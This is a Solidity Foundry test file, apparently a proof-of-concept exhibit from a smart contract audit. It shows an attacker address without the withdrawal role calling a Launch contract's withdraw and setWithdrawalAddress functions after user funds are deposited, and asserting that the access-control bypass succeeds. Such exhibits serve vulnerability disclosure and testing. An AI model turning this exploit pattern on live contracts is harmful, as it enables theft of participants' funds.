// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_267_L06_r2 is ExhibitHarness {
    address internal attacker = address(0xA11CE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(user1);
        _attacker(attacker);
        _protocol(address(launch));
        _measureToken(address(currency));

        _setupCompletedGroupWithFunds();

        uint256 amount = 1000 * 10 ** launch.tokenDecimals();

        bytes memory withdrawData = abi.encodeWithSelector(Launch.withdraw.selector, address(currency), amount);
        vm.prank(attacker);
        bool ok = _bypass("withdraw by non-withdrawal role", address(launch), withdrawData);
        assertTrue(ok, "bypass failed: attacker could not withdraw");

        bytes memory setData = abi.encodeWithSelector(Launch.setWithdrawalAddress.selector, attacker);
        vm.prank(attacker);
        bool ok2 = _bypass("setWithdrawalAddress by non-withdrawal role", address(launch), setData);
        assertTrue(ok2, "bypass failed: attacker could not set withdrawal address");
        assertEq(launch.withdrawalAddress(), attacker, "withdrawal address not changed");
    }

    function _setupCompletedGroupWithFunds() private {
        _setupLaunchGroup();

        ParticipationRequest memory req = _createParticipationRequest();
        bytes memory sig = _signRequest(abi.encode(req));
        uint256 amount = _getCurrencyAmount(req.launchGroupId, req.currency, req.tokenAmount);

        vm.startPrank(user1);
        currency.approve(address(launch), amount);
        launch.participate(req, sig);
        vm.stopPrank();

        bytes32[] memory winners = new bytes32[](1);
        winners[0] = testLaunchParticipationId;
        vm.prank(operator);
        launch.finalizeWinners(testLaunchGroupId, winners);

        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);
    }
}
